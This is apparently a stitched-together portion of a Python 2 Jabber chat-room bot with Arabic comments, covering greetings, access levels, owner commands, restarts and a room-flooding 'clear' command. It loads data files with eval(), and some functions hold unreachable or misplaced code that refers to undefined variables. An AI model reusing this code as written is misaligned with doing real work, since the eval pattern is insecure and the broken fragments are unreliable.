                return
        file='rooms-data/'+s[1]+'/commoff.py'
        get_commoff(s[1])
        if p:
                if not p in COMMAND1S:
                        reply(type, s, s[2]+' : '+Xcommo[2])
                        return
                if not p in COMMOFF[s[1]]:
                        reply(type, s, s[2]+' : '+Xcommo[4])
                        return
                db=eval(read_file(file))
                if p in db:
                        del db[p]
                write_file(file, str(db))
                reply(type, s, s[2]+' : '+Xcommo[7]+p)
                get_commoff(s[1])
        else:
                reply(type, s, s[2]+' : '+' | '.join(COMMOFF[s[1]].keys()))
def get_commoff(gch):
        global COMMOFF
        COMMOFF[gch]={}
        file='rooms-data/'+gch+'/commoff.py'
        check_file(gch, 'commoff.py')
        db=eval(read_file(file))
        if db:
                COMMOFF[gch]=db


register(handler_commoff, Xcommo[0], 30)
register(handler_common, Xcommo[1], 30)
register_stage1_init(get_commoff)

######################################################
######################################################
#ترحيب الخاص
def atjoin_greetex(groupchat, nick, aff, role, cljid):
        y = 0
        res_1 = ''
        if 1==1:

                DBPATH='rooms-data/'+groupchat+'/Greet.py'
                if check_file(groupchat,'Greet.py'):
                        GREETEX = eval(read_file(DBPATH))
                        if aff in GREETEX.keys():
                                mas = GREETEX[aff]
                                res = random.choice(mas)

                                res_ = string.split(res, ' ', res.count(' '))

                                while y != len(res_):
#					if '%NICK%' == res_[y]:
                                        if res_[y].count('nick')>0:
                                                if res_[y].count(',')>0:
                                                        res_[y] = nick+','
                                                if res_[y].count('.')>0:
                                                        res_[y] = nick+'.'
                                                if res_[y].count('!')>0:
                                                        res_[y] = nick+'!'
                                                if res_[y].count('?')>0:
                                                        res_[y] = nick+'?'
                                                if (res_[y].count(',')==0) & (res_[y].count('.')==0) & (res_[y].count('!')==0) & (res_[y].count('?')==0):
                                                        res_[y] = nick
                                        res_1 = res_1 + res_[y]
                                        res_1 = res_1 + ' '
                                        y = y + 1
					
                                msg(cljid, groupchat+'/'+nick, res_1)

def greetex_work(aff='',greet='',gch=''):
        mas = ['0']
        DBPATH='rooms-data/'+gch+'/Greet.py'
        if check_file(gch,'Greet.py'):
                greetexdb = eval(read_file(DBPATH))
                if aff and greet:
                        if not aff in greetexdb.keys():
                                try:
                                        mas = greetexdb[aff]
                                except:
                                        #msg('', str(len(mas)))
                                        mas[ len(mas)  - 1] = greet
                                mas[ len(mas) - 1 ] = greet
                                greetexdb[aff]=mas
                                write_file(DBPATH, str(greetexdb))
                                return 1
                        else:
                                try:
                                        mas = greetexdb[aff]
                                        mas = mas + [greet]
                                except:
                                        #msg('', str(len(mas)))
                                        mas[0] = greet
                                greetexdb[aff]=mas
                                write_file(DBPATH, str(greetexdb))
                                return 1
                elif aff:
                        if aff in greetexdb.keys():
                                del greetexdb[aff]
                                write_file(DBPATH, str(greetexdb))
                                return 1
                        return 0
                else:
                        return 0

def handler_greetex(type, source, parameters):
        if not parameters:
                reply(type, source, source[2]+' : '+Xgreetex[4]%("owner","admin","member","none"))
                return

        if parameters.count(' ')==0:
#		msg('', u'Отладка: '+affi+u' '+str(answ)+u' '+source[1])
                answ=greetex_work(parameters, gch=source[1])
                if answ:
                        reply(type, source, source[2]+' : '+Xgreetex[10])
                        return
                else:
                        reply(type, source, source[2]+' : '+Xgreetex[5])
                        return

        parameters=parameters.strip()
        rawgreet = string.split(parameters, ' ', 1)
        if not len(rawgreet)==2:
                reply(type, source, source[2]+' : '+Xgreetex[7])
                return
        greet=rawgreet[1].strip()
        affi=rawgreet[0].strip()
        if (affi != 'none') & (affi != 'member') & (affi != 'admin') & (affi != 'owner') & (affi != 'اظهار') & (affi != 'مسح'):
                msg(source[1], Xgreetex[5])
                return

        answ=greetex_work(affi, "nick "+greet, source[1])
	
        if answ:
                reply(type, source, source[2]+' : '+Xgreetex[8]%(affi,"s"))
        else:
                reply(type, source, source[2]+' : '+Xgreetex[9])

        if not greet:
                answ=greetex_work(affi, gch=source[1])
                if answ:
                        reply(type, source, source[2]+' : '+Xgreetex[12])
                        return
                else:
                        reply(type, source, source[2]+' : '+Xgreetex[11])
                        return

register(handler_greetex, Xgreetex[2], 30)
register_join_handler(atjoin_greetex)

######################################################
######################################################
#ترحيب العام
def atjoin_greetex1(groupchat, nick, aff, role, cljid):
        ko = 0
        res_14 = ''
        if 1==1:

                DBPATH1='rooms-data/'+groupchat+'/Greet1.py'
                if check_file(groupchat,'Greet1.py'):
                        GREETEX1 = eval(read_file(DBPATH1))
                        if aff in GREETEX1.keys():
                                msr = GREETEX1[aff]
                                res75 = random.choice(msr)

                                res_t = string.split(res75, ' ', res75.count(' '))

                                while ko != len(res_t):
#					if '%NICK%' == res_t[ko]:
                                        if res_t[ko].count('nick')>0:
                                                if res_t[ko].count(',')>0:
                                                        res_t[ko] = nick+','
                                                if res_t[ko].count('.')>0:
                                                        res_t[ko] = nick+'.'
                                                if res_t[ko].count('!')>0:
                                                        res_t[ko] = nick+'!'
                                                if res_t[ko].count('?')>0:
                                                        res_t[ko] = nick+'?'
                                                if (res_t[ko].count(',')==0) & (res_t[ko].count('.')==0) & (res_t[ko].count('!')==0) & (res_t[ko].count('?')==0):
                                                        res_t[ko] = nick
                                        res_14 = res_14 + res_t[ko]
                                        res_14 = res_14 + ' '
                                        ko = ko + 1
					
                                msg(cljid, groupchat, res_14)

def greetex_work1(aff='',greetx='',gch=''):
        msr = ['0']
        DBPATH1='rooms-data/'+gch+'/Greet1.py'
        if check_file(gch,'Greet1.py'):
                greetexdb1 = eval(read_file(DBPATH1))
                if aff and greetx:
                        if not aff in greetexdb1.keys():
                                try:
                                        msr = greetexdb1[aff]
                                except:
                                        #msg('', str(len(msr)))
                                        msr[ len(msr)  - 1] = greetx
                                msr[ len(msr) - 1 ] = greetx
                                greetexdb1[aff]=msr
                                write_file(DBPATH1, str(greetexdb1))
                                return 1
                        else:
                                try:
                                        msr = greetexdb1[aff]
                                        msr = msr + [greetx]
                                except:
#					msg('', str(len(msr)))
                                        msr[0] = greetx
                                greetexdb1[aff]=msr
                                write_file(DBPATH1, str(greetexdb1))
                                return 1
                elif aff:
                        if aff in greetexdb1.keys():
                                del greetexdb1[aff]
                                write_file(DBPATH1, str(greetexdb1))
                                return 1
                        return 0
                else:
                        return 0

def handler_greetex1(type, source, parameters):
        if not parameters:
                reply(type, source, source[2]+' : '+Xgreetex[3]%("owner","admin","member","none"))
                return

        if parameters.count(' ')==0:
#		msg('', u'Отладка: '+affi+u' '+str(answ)+u' '+source[1])
                answ=greetex_work1(parameters, gch=source[1])
                if answ:
                        reply(type, source, source[2]+' : '+Xgreetex[10])
                        return
                else:
                        reply(type, source, source[2]+' : '+Xgreetex[6])
                        return

        parameters=parameters.strip()
        rawgreet = string.split(parameters, ' ', 1)
        if not len(rawgreet)==2:
                reply(type, source, source[2]+' : '+Xgreetex[7])
                return
        greetx=rawgreet[1].strip()
        affi=rawgreet[0].strip()
        if (affi != 'none') & (affi != 'member') & (affi != 'admin') & (affi != 'owner') & (affi != 'اظهار') & (affi != 'مسح'):
                msg(source[1], Xgreetex[6])
                return

        answ=greetex_work1(affi, "nick "+greetx, source[1])
	
        if answ:
                reply(type, source, source[2]+' : '+Xgreetex[8]%(affi,"s"))
        else:
                reply(type, source, source[2]+' : '+Xgreetex[9])

        if not greetx:
                answ=greetex_work1(affi, gch=source[1])
                if answ:
                        reply(type, source, source[2]+' : '+Xgreetex[12])
                        return
                else:
                        reply(type, source, source[2]+' : '+Xgreetex[11])
                        return

register(handler_greetex1, Xgreetex[1], 30)
######################################################
######################################################

register_join_handler(atjoin_greetex1)
def handler_greet(type,source,parameters):
                reply(type, source, source[2]+' : '+Xgreetex[13])
register(handler_greet, Xgreetex[0], 0)

######################################################
######################################################

# -*- coding: utf-8 -*-


def change_access_temp(gch, source, level=0):
        global ACCBYCONF
        jid = get_true_jid(source)
        try:
                level = int(level)
        except:
                level = 0
        if not ACCBYCONF.has_key(gch):
                ACCBYCONF[gch] = gch
                ACCBYCONF[gch] = {}
        if not ACCBYCONF[gch].has_key(jid):
                ACCBYCONF[gch][jid]=jid
        ACCBYCONF[gch][jid]=level

def change_access_perm(gch, source, level=None):
        global ACCBYCONF
        jid = get_true_jid(source)
        try:
                level = int(level)
        except:
                pass
        temp_access = eval(read_file(ACCBYCONF_FILE))
        if not temp_access.has_key(gch):
                temp_access[gch] = gch
                temp_access[gch] = {}
        if not temp_access[gch].has_key(jid):
                temp_access[gch][jid]=jid
        if level:
                temp_access[gch][jid]=level
        else:
                del temp_access[gch][jid]
        write_file(ACCBYCONF_FILE, str(temp_access))
        if not ACCBYCONF.has_key(gch):
                ACCBYCONF[gch] = gch
                ACCBYCONF[gch] = {}
        if not ACCBYCONF[gch].has_key(jid):
                ACCBYCONF[gch][jid]=jid
        if level:
                ACCBYCONF[gch][jid]=level
        else:
                del ACCBYCONF[gch][jid]
        get_access_levels(source[3])

def change_access_perm_glob(source, level=0):
        global GLOBACCESS
        jid = get_true_jid(source)
        temp_access = eval(read_file(GLOBACCESS_FILE))
        if level:
                temp_access[jid] = level
        else:
                del temp_access[jid]
        write_file(GLOBACCESS_FILE, str(temp_access))
        get_access_levels(source[3])

def change_access_temp_glob(source, level=0):
        global GLOBACCESS
        jid = get_true_jid(source)
        if level:
                GLOBACCESS[jid] = level
        else:
                del GLOBACCESS[jid]


def handler_access_view_access(type, source, parameters):
        accdesc={'0':Xaccess[3],'1':Xaccess[4],'10':Xaccess[5],'11':Xaccess[6],'15':Xaccess[7],'16':Xaccess[8],'20':Xaccess[9],'30':Xaccess[10],'40':Xaccess[11],'100':Xaccess[12]}
        if not parameters:
                level=str(user_level(source[1]+'/'+source[2], source[1]))
                if level in accdesc.keys():
                        levdesc=accdesc[level]
                else:
                        levdesc=''
                reply(type, source, source[2]+' : '+Xaccess[13]+level+u' '+levdesc)
        else:
                if not source[1] in GROUPCHATS:
                        reply(type, source, u'هذا الامر في الغرف')
                        return
                nicks = GROUPCHATS[source[1]].keys()
                if parameters.strip() in nicks:
                        level=str(user_level(source[1]+'/'+parameters.strip(),source[1]))
                        if level in accdesc.keys():
                                levdesc=accdesc[level]
                        else:
                                levdesc=''
                        reply(type, source, level+' '+levdesc)
                else:
                        reply(type, source, source[2]+' : '+Xaccess[14])

register(handler_access_view_access, Xaccess[0], 0)
#الاكسز
######################################################
######################################################
#اعطاء اكسز
def handler_bot_owner(type, source, parameters):    
        if not parameters:
                        reply(type, source, source[2]+' : '+XbOtOwner[1])
                        return		
        if parameters:
                global GLOBACCESS                    
                slaefr = parameters.strip().split()
                if len(slaefr)<1:
                        reply(type, source, u'Wrong Arguments!')
                        return
                if len(slaefr) > 2:
                        reply(type, source, source[2]+' : '+XbOtOwner[2])
                        return
                jid=get_true_jid(source[1]+'/'+source[2])
                if parameters.count(XbOtOwner[11]) and slaefr[1] in GLOBACCESS:
                        reply(type, source, slaefr[1]+XbOtOwner[3])
                        return
                if parameters.count(XbOtOwner[11]) and parameters.count('@') and parameters.count('.'):
                        roster_add(slaefr[1], source[3])
                        reply(type, source, source[2]+' : '+XbOtOwner[4])						
                        change_access_perm_glob(slaefr[1], 100)
                        return
                if parameters.count(XbOtOwner[12]) and not slaefr[1] in GLOBACCESS:
                        reply(type, source, source[2]+' : '+XbOtOwner[5])
                        return
                if parameters.count(XbOtOwner[12]) and slaefr[1] in GLOBACCESS:
                        reply(type, source, source[2]+' : '+XbOtOwner[6])	
                        roster_del(slaefr[1], source[3])						
                        change_access_perm_glob(slaefr[1], 0)
                        return
                if parameters.count(XbOtOwner[13]) and not parameters.count('@'):
                        GLOBACCESS = eval(read_file(GLOBACCESS_FILE))
                        for jid in ADMINS:
                                GLOBACCESS[jid] = 100
                                write_file(GLOBACCESS_FILE, str("{'"+XbOtOwner[10]+"': 100}"))
                                reply(type, source, source[2]+' : '+XbOtOwner[7]+str(len(GLOBACCESS.keys()))+' action\'s.')
                                return
                if parameters.count(XbOtOwner[14]) and not parameters.count('@'):
                        res1 = XbOtOwner[8]
                        res1_ = u''
                        i = 0
                        if len(GLOBACCESS) == 1:
                                reply(type, source, source[2]+' : '+XbOtOwner[9])
                                return
                        GLOBACCESS = eval(read_file(GLOBACCESS_FILE))
                        for jid in GLOBACCESS:
                                if GLOBACCESS[jid] >=8:
                                        i += 1
                                        if GLOBACCESS[jid] == 100:
                                                inf = ''
                                        res1_+= ' | '+jid+inf
                        if res1_ == '':
                                res1_ = u'Empty'
                        res1 += res1_
                        reply(type,source,res1)
                else:						
                        reply(type, source, source[2]+' : '+XbOtOwner[1])	
                                                                     
def get_access_levels(cljid):
        global GLOBACCESS
        global ACCBYCONFFILE
        for jid in ADMINS:
                GLOBACCESS[jid] = 100
                write_file(GLOBACCESS_FILE, str(GLOBACCESS))

register(handler_bot_owner, XbOtOwner[0], 100)
register_stage0_init(get_access_levels)

######################################################
######################################################
#ريستارت تلقائي
def check_jids_connect(*an):
    try:
        if "no" not in AuTo_ResTarT:
            time.sleep(TimeResTart)
            p = domish.Element(('jabber:client', 'presence'))
            p['type'] = 'unavailable'
            p.addElement('status').addContent(u'BoT AuTo ResTarT')
            for x in CLIENTS.keys():
                reactor.callFromThread(dd, p, CLIENTS[x])
            reactor.stop()
            time.sleep(2)
            os.execl(sys.executable, sys.executable, sys.argv[0])
    except: pass
register_stage0_init(check_jids_connect)

#########
# -*- coding: utf-8 -*-

TRAF_FROM_MUC = {}

bot_start = str(datetime.datetime.today())[:-7]

def turn_byte(b):
    if b<1024:
        return str(b)+u'b'
    if b>=1024:
        b=b/1024
        if b<1024:
            return str(b)+u'ذڑb'
        return str(b/1024)+u'ذœb'

		
#rss#####
uu_RES={}

tymo={"test":1}

from threading import Timer

class RepeatedTimer(object):
    def __init__(self, interval, function,cljid,neno1,room):	  
        self._timer     = None
        self.interval   = interval
        self.function   = function
        self.cljid      = cljid
        self.neno      = neno1	
        self.room      = room			
        self.is_running = False
        self.tymoo=None
        self.start()		
    def _run(self):
        self.is_running = False
        try:		
         ytrx44= uu_RES[self.room][self.neno].keys() 
         jjjj =''.join(str(unicode(ytrx44)))
         jj34=jjjj.replace("[","").replace("]","")			 
         self.tymoo= int(jj34)	
        except: pass		 
        self.start()
        if self.room in uu_RES:
         if self.neno in uu_RES[self.room ]:			 
          self.function(self.neno,self.cljid,self.room)			 

        
    def start(self):
        if not self.is_running:
            self._timer = Timer(self.interval, self._run)		
            self._timer.start()
            self.is_running = False

######################################################
######################################################
#مجموعة اوامر الاونر
def hnd_restart(type, source, parameters):
    if parameters:
        if parameters.lower() in [u'timer',u'yyyyy']:
            #reply(type, source, u'ممممم')
            p = domish.Element(('jabber:client', 'presence'))
            #p['type'] = 'unavailable'
            p.addElement('show').addContent('dnd')
            p.addElement('status').addContent(u'ممممم')
            for x in CLIENTS.keys():
                reactor.callFromThread(dd, p, CLIENTS[x])
            time.sleep(180)
            hnd_restart(type, source, str())
            return
        if parameters.lower() in [u'icq',u'ممممم']:
            if 'icq_restart' in globals().keys() and UIN and ENABLE_ICQ=='1' and ICQ_PASS:
                icq_restart()
                #reply(type, source, u'UIN'+UIN)
                return
            else:
                #reply(type, source, u'مممممم ICQ')
                return
        list = [x for x in range(10) if GENERAL_CONFIG("Bot_jid"+str(x)).count(parameters.lower())]
        if not list:
            if GENERAL_CONFIG("Bot_jid").count(parameters.lower()):
                a, b = GENERAL_CONFIG("Bot_jid"), GENERAL_CONFIG("Bot_pass")
                #reply(type, source, u'ممممممم:\n'+a)
                reactor.callFromThread(MelodX, b, a)
                return
            #reply(type, source, u'ممممم '+parameters.lower()+u'ممممم')
            return
        if len(list)>1:
            #reply(type, source, u'مممممممم!')
            return
        istr = str(list[0])
        a, b = GENERAL_CONFIG("Bot_jid"+istr), GENERAL_CONFIG("Bot_pass"+istr)
        if not b:
            #reply(type, source, u'ممممم')
            return
        #reply(type, source, u'مممممممممم:'+a)
        reactor.callFromThread(MelodX, b, a)
        return
    reply(type, source, source[2]+' : '+Xowner[28])
    p = domish.Element(('jabber:client', 'presence'))
    p['type'] = 'unavailable'
    p.addElement('status').addContent(Xowner[29])
    for x in CLIENTS.keys():
        reactor.callFromThread(dd, p, CLIENTS[x])
    reactor.stop()
    time.sleep(2)
    os.execl(sys.executable, sys.executable, sys.argv[0])

def hnd_off(type, source, parameters):
    reply(type, source, source[2]+' : '+Xowner[26])
    p = domish.Element(('jabber:client', 'presence'))
    p['type'] = 'unavailable'
    p.addElement('status').addContent(Xowner[27])
    for x in CLIENTS.keys():
        reactor.callFromThread(dd, p, CLIENTS[x])
    reactor.stop()
    os._exit(1)

def hnd_wherei(type, source, parameters):
    rep=''
    n=0
    inmuc = 0
    list=[]
    txt=eval(read_file('rooms-data/chatroom.py'))
    for x in txt.keys():
        if x.count('@con') or not x in CLIENTS.keys():
            continue
        ii = txt.keys().index(x)+1
        rep+=Xowner[21]+x+'/STRONG_BOT'+'\n\nقائمة روماتي هي : \n'
        for c in txt[x].keys():
            if c in GROUPCHATS.keys():
                inmuc = len([x for x in GROUPCHATS[c].keys() if GROUPCHATS[c][x]['ishere']])
                if not inmuc:
                    list.append(c)
                rep+=c+' ('+str(inmuc)+')\n'
    if list:
        rep+=Xowner[22]+', '.join(list)+Xowner[23]
    if parameters.count(u'') and not parameters.count(u'  '):
       reply('chat', source, Xowner[24]+Xowner[25]+str(len(GROUPCHATS))+'  روم  '+rep)
    if parameters.count(u'  '):
       reply(type, source, u' :\n'+str(len(GROUPCHATS)))
	

def hnd_proper(t, s, p):
    import shutil
    n, rem = 0, []
    list = [x for x in GROUPCHATS.keys() if len(GROUPCHATS[x])==0]
    if list:
        txt = eval(read_file('rooms-data/chatroom.py'))
        for x in list:
            if not x or x.isspace():
                continue

            try: del GROUPCHATS[x]
            except: pass

            try:
                if os.path.isdir(os.path.join('rooms-data',x)) and os.path.exists(os.path.join('rooms-data',x)):
                    shutil.rmtree(os.path.join('rooms-data',x))
                    n+=1
                    rem.append(x)
                    if "JOIN_TIMER" in globals().keys():
                        if x in JOIN_TIMER.keys():
                            del JOIN_TIMER[x]
            except: pass
            hnd_proper_cfg(list)
        reply(t, s, s[2]+' : '+Xowner[19]+str(n)+'):\n'+', '.join(rem))
    else: reply(t, s, s[2]+' : '+Xowner[20])

def hnd_proper_cfg(list):
    if list:
        file = 'rooms-data/chatroom.py'
        db = eval(read_file(file))
        for x in db.keys():
            try:
                for c in db[x].keys():
                    if c in list:
                        del db[x][c]
            except: continue
        write_file(file, str(db))
        

def hnd_join(t, s, p):
    if not p:
        reply(t, s, s[2]+' : '+Xowner[7])
        return
        if p.count('@con') or p.count('@chat'):
                ss = p.split()
                try:
                        nick = re.findall('nick\s{0,2}=\s{0,2}(.*?)([ ,]|$)',p)[0][0]
                        if not nick or len(nick)<2 or nick.isspace():
                                nick = DEFAULT_NICK
                except: pass
                p = ss[0]
    if not p.count('.'):
        p = p+Xowner[11]
    #unicodedata.category
    packet = IQ(CLIENTS[s[3]], 'get')
    packet.addElement('query', 'jabber:iq:version')
    packet.addCallback(hnd_join_result, t, s, p)
    reactor.callFromThread(packet.send, p)

def hnd_join_result(type, source, parameters, x):
    global DEFSTAT
    file = 'rooms-data/chatroom.py'
    level = int(user_level(source[1]+'/'+source[2], source[1]))
    if x['type'] == 'error':
        try: code = [c['code'] for c in x.children if (c.name=='error')]
        except: code = []
        if code:
            if code[0] in ['404']:
                reply(type, source, source[2]+' : '+Xowner[8])
                return
            if code[0] in ['403']:
                reply(type, source, source[2]+' : '+Xowner[9])
                return
    jid=get_true_jid(source[1]+'/'+source[2])
    parameters=parameters.lower()
    try: os.path.exists(parameters)
    except:
        reply(type, source, source[2]+' : '+Xowner[10])
        return
    db=eval(read_file(file))
    if not source[3] in db:
        db[source[3]]={}
    for x in db.keys():
        for c in db[x].keys():
            if x!= source[3] and c == parameters:
                if level<40 and x in CLIENTS.keys():
                    #reply(type, source, u'ممممم:\n'+parameters)
                    return
                else:
                    reply(type, source, u'يرجى الانتباه انا متواجد هناك بالحساب التالي:\n('+x+')\n تم سحبي من الحساب الاول والدخول بالحساب الثاني :\n('+source[3]+')'+" ")
                    hnd_leave(type, source, parameters)
                    try:
                        for x in db.keys():
                            for c in db[x].keys():
                                if c==parameters:
                                    del db[x][c]
                                    if c in GROUPCHATS.keys():
                                        del GROUPCHATS[c]
                    except Exception as err:
                        try: print err.message,'error join'
                        except: pass
                    #time.sleep(2)
    frm = source[1]+'/'+source[2]
    db[source[3]][parameters]={'from':frm}
    write_file(file, str(db))
    callback=source[1]+'/'+source[2]
    if type in ['groupchat','public'] and source[1] in GROUPCHATS:
        callback=source[1]
    JOIN_CALLBACK[parameters]=callback
    join(parameters, DEFAULT_NICK, source[3])

def hnd_leave(type, source, parameters):
    if parameters and parameters[:1]=='#' and not parameters.count('@con'):
        if not hasattr(IRC, 'left'):
            reply(type, source, u'IRC .......·!')
            return
        IRC.left(parameters.encode('utf-8'))
        file = 'rooms-data/channel.py'
        db = eval(read_file(file))
        if parameters in db.keys():
            del db[parameters]
            write_file(file, str(db))
        reply(type, source, u'. '+parameters)
        return
    if not parameters and not source[1] in GROUPCHATS:
        return
    level = int(user_level(source[1]+'/'+source[2], source[1]))
    file = 'rooms-data/chatroom.py'
    if not parameters:
        db=eval(read_file(file))
        if source[3] in db and source[1] in db[source[3]]:
            del db[source[3]][source[1]]
            write_file(file, str(db))
        if source[1] in GROUPCHATS:
            del GROUPCHATS[source[1]]
        leave(source[1],Xowner[12]+source[2], source[3])
        try: log_write(Xowner[12]+source[2], '', 'public', source[1])
        except: pass
    else:
        parameters = parameters.lower()
        if level<40:
            reply(type, source, source[2]+' : '+Xowner[13])
            return
        if not parameters.count('@con'):
            parameters = parameters+'@c'
        db = eval(read_file(file))
        
        botjid = [x for x in db.keys() if hasattr(db[x], 'keys') and parameters in db[x].keys()]

        rep = ''

        if "JOIN_TIMER" in globals().keys() and parameters in JOIN_TIMER.keys():
                del JOIN_TIMER[parameters]
                rep+= u' '
        if parameters in GROUPCHATS.keys():
            del GROUPCHATS[parameters]
            rep+= u' '
        if botjid:
            botjid = botjid[0]
            if parameters in db[botjid].keys():
                del db[botjid][parameters]
                write_file(file, str(db))
                rep+= u' '
        else:
            if not rep or rep.isspace():
                reply(type, source, source[2]+' : '+Xowner[14])
                return
            else:
                reply(type, source, rep)
                return
        leave(parameters, '', botjid)
        try: log_write(u''+source[2], '', 'public', parameters)
        except: pass
        if source[1] in GROUPCHATS.keys():
            reply(type, source, source[2]+' : '+Xowner[15]+parameters+'> ( '+botjid+')\n'+rep)
    
    def popen_read(cmd):
        pr = os.popen(cmd)
        data = pr.read()
        pr.close()
        return data
    
        if os.name=='posix':
                try:
                #pr = os.popen('ps -o rss -p %s' % os.getpid())
                 ls = popen_read('ps -o rss -p %s' % os.getpid()).splitlines()#pr.readlines()
                 if len(ls) >= 2:
                        mem = ls[1].strip()
                #pr.close()
                except: pass
        if mem: rep += u'' % (round(int(mem),1) / 1024)
        try:
            ls = popen_read('ps -p '+str(os.getpid())+' -o %cpu' ).splitlines()
            if len(ls) >= 2:
                cpu = ls[1].strip()
        except: pass
        if cpu: rep += u'- ..\n'

    rep+=u''+str(INFMELODY['imsg']+INFMELODY['jmsg'])+':\n'
    rep+=u'   '+(str(INFMELODY['imsg']) if hasattr(ICQ, 'sendMessage') else u'')+'\n'
    rep+=u'  '+str(INFMELODY['jmsg'])+'\n'
    rep+=u''+str(INFMELODY['tin']/1024)+u' '+str(INFMELODY['tout']/1024)+u''
    rep+=u''+str(INFMELODY['out'])+'\n'
    rep+=u''+str(INFMELODY['auth'])+'\n'
    reply(type, source, source[2]+' : '+Xowner[16])

def hnd_globmsg(type, source, parameters):
    file = 'rooms-data/chatroom.py'
    db = eval(read_file(file))
    if not GROUPCHATS or not parameters:
        return
    if not db:
        return
    for x in db.keys():
        for c in db[x].keys():
            if c in GROUPCHATS:
                msg(x, c, Xowner[17]+parameters)
    reply(type, source, source[2]+' : '+Xowner[18]+str(len(GROUPCHATS)))


clearstartnew = 1
def hnd_clear(type, source, parameters):  
 global clearstartnew 
 if "status" in Config_Clear:
    if not source[1] in GROUPCHATS:
        return
    clearstartnew+=1
    p = domish.Element(('jabber:client', 'presence'))
    p['to'] = u'%s/%s' % (source[1], DEFAULT_NICK)
    try:
                p.addElement('status').addContent("جاري تنظيف الروم")
                p.addElement('show').addContent('dnd')
    except: pass		
    reactor.callFromThread(dd, p, CLIENTS[source[3]])		       
    for x in range(1, 21):            
        time.sleep(1.30)
        msg(source[3], source[1], '' or parameters)
    time.sleep(2)
    p = domish.Element(('jabber:client', 'presence'))
    p['to'] = u'%s/%s' % (source[1], DEFAULT_NICK)
    try:
                p.addElement('status').addContent(statusz)
                p.addElement('show').addContent('chat')
    except: pass		
    reactor.callFromThread(dd, p, CLIENTS[source[3]])
    clearstartnew=1
	
 elif "room" in Config_Clear and clearstartnew ==1:
    if not source[1] in GROUPCHATS:
        return	
    clearstartnew+=1
    
    p = domish.Element(('jabber:client', 'presence'))
    p['to'] = u'%s/%s' % (source[1], DEFAULT_NICK)
    try:
                p.addElement('status').addContent("يتم الآن تنظيف الروم من الكلام")
                p.addElement('show').addContent('dnd')
    except: pass		
    reactor.callFromThread(dd, p, CLIENTS[source[3]])				
    if not parameters:
     rang=0
     msgx=""  
     reply('groupchat', source, source[2]+' : '+Xclear[3])        
     for x in range(0, rang):            
        time.sleep(4.30)
        msg(source[3], source[1], msgx)
     reply('groupchat', source, source[2]+' : '+Xclear[4])	
     clearstartnew=1	 
    else:
     sp=parameters.split() 
     try: 
      if parameters	in CENSORX:
       msgx="***"		   
      elif nawrsx1(parameters, source[1]):	
       msgx="***"		  
      elif nawrs1(parameters, source[1]):		
       msgx="***"	
      else:	   
       msgx=sp[0]	  
     except: msgx="" 
     try: 
      if int(sp[1]) >= 20:rang=1
      else:	rang= int(sp[1]) 
     except: rang=0
     reply('groupchat', source, source[2]+' : '+Xclear[3])        
     for x in range(0, rang):            
        time.sleep(1.30)
        msg(source[3], source[1], msgx)
     reply('groupchat', source, source[2]+' : '+Xclear[4])	
     clearstartnew=1
    p = domish.Element(('jabber:client', 'presence'))
    p['to'] = u'%s/%s' % (source[1], DEFAULT_NICK)
    try:
                p.addElement('status').addContent(statusz)
                p.addElement('show').addContent('chat')
    except: pass		
    reactor.callFromThread(dd, p, CLIENTS[source[3]])	
 else:
  if clearstartnew ==1:
    if not source[1] in GROUPCHATS:
        return	
    clearstartnew+=1
    if not parameters:
     rang=0
     msgx=""  
     reply('groupchat', source, source[2]+' : '+Xclear[3])        
     for x in range(0, rang):            
        time.sleep(1.30)
        msg(source[3], source[1], msgx)
     reply('groupchat', source, source[2]+' : '+Xclear[4])	
     clearstartnew=1	 
    else:
     sp=parameters.split() 
     try: 
      if parameters	in CENSORX:
       msgx="***"		   
      elif nawrsx1(parameters, source[1]):	
       msgx="***"		  
      elif nawrs1(parameters, source[1]):		
       msgx="***"	
      else:	   
       msgx=sp[0]	  
     except: msgx="" 
     try: 
      if int(sp[1]) >= 20:rang=1
      else:	rang= int(sp[1]) 	 
     except: rang=0
     reply('groupchat', source, source[2]+' : '+Xclear[3])        
     for x in range(0, rang):            
        time.sleep(1.30)
        msg(source[3], source[1], msgx)
     reply('groupchat', source, source[2]+' : '+Xclear[4])	
     clearstartnew=1

register(hnd_proper, Xowner[4], 100)
register(hnd_globmsg, Xowner[5], 100)
register(hnd_restart, Xowner[3], 100)
register(hnd_wherei, Xowner[2], 100)
register(hnd_off, Xowner[6], 100)
register(hnd_join, Xowner[0], 100)
register(hnd_leave, Xowner[1], 100)
register(hnd_clear, Xclear[0], 20)
register(hnd_clear, Xclear[1], 20)
register(hnd_clear, Xclear[2], 20)
######################################################
######################################################
# -*- coding: utf-8 -*-
#الكابس
def CAPS(type, source, parameters):
        if parameters:
                if GROUPCHATS.has_key(source[1]) and GROUPCHATS[source[1]].has_key(parameters):
                        caps=GROUPCHATS[source[1]][parameters]['caps']
                        caps2=GROUPCHATS[source[1]][source[2]]['caps2']                         
                        if caps:
                                reply(type, source, source[2]+' : '+XCaps[1]%(caps,caps2)) 
                        else:
                                reply(type, source, source[2]+' : '+XCaps[2])
                else:
                        reply(type, source, source[2]+' : '+XCaps[3])
        else:
                if GROUPCHATS.has_key(source[1]) and GROUPCHATS[source[1]].has_key(source[2]):
                        caps=GROUPCHATS[source[1]][source[2]]['caps']
                        caps2=GROUPCHATS[source[1]][source[2]]['caps2']                        
                        if caps:
                                reply(type, source, source[2]+' : '+XCaps[1]%(caps,caps2)) 
                        else:
                                reply(type, source, source[2]+' : '+XCaps[2])

def CAPS2(prs, cljid):
  try:
    jid = prs['from'].split('/')
    groupchat = jid[0]
    nick = prs['from'][len(groupchat)+1:]
    try: caps1 = [i for i in prs.children if i.name=='c'][0]
    except: caps1 = ""	
    try: caps = caps1['node']
    except: caps  = "No Caps"
    try: caps2 = caps1['ext']
    except: caps2  = "No Ext"	    
    if groupchat in GROUPCHATS and nick in GROUPCHATS[groupchat]:
                GROUPCHATS[groupchat][nick]['caps']=caps
                GROUPCHATS[groupchat][nick]['caps2']=caps2                
  except: pass	                
register_presence_handler(CAPS2)
register(CAPS, XCaps[0], 20)

def CAPS3(type, source, parameters):
 if type == 'chat':	
        if parameters:
                if GROUPCHATS.has_key(source[1]) and GROUPCHATS[source[1]].has_key(parameters):
                        caps3=GROUPCHATS[source[1]][parameters]['caps3']                    
                        if caps3:
                                reply(type,source, "error: "+unicode(caps3.toXml()))
                        else:
                                reply(type,source, "no ")
                else:
                        reply(type,source, "ليس هنا")
        else:
                if GROUPCHATS.has_key(source[1]) and GROUPCHATS[source[1]].has_key(source[2]):
                        caps3=GROUPCHATS[source[1]][source[2]]['caps3']                    
                        if caps3:
                                reply(type,source, "error: "+unicode(caps3.toXml()))
                        else:
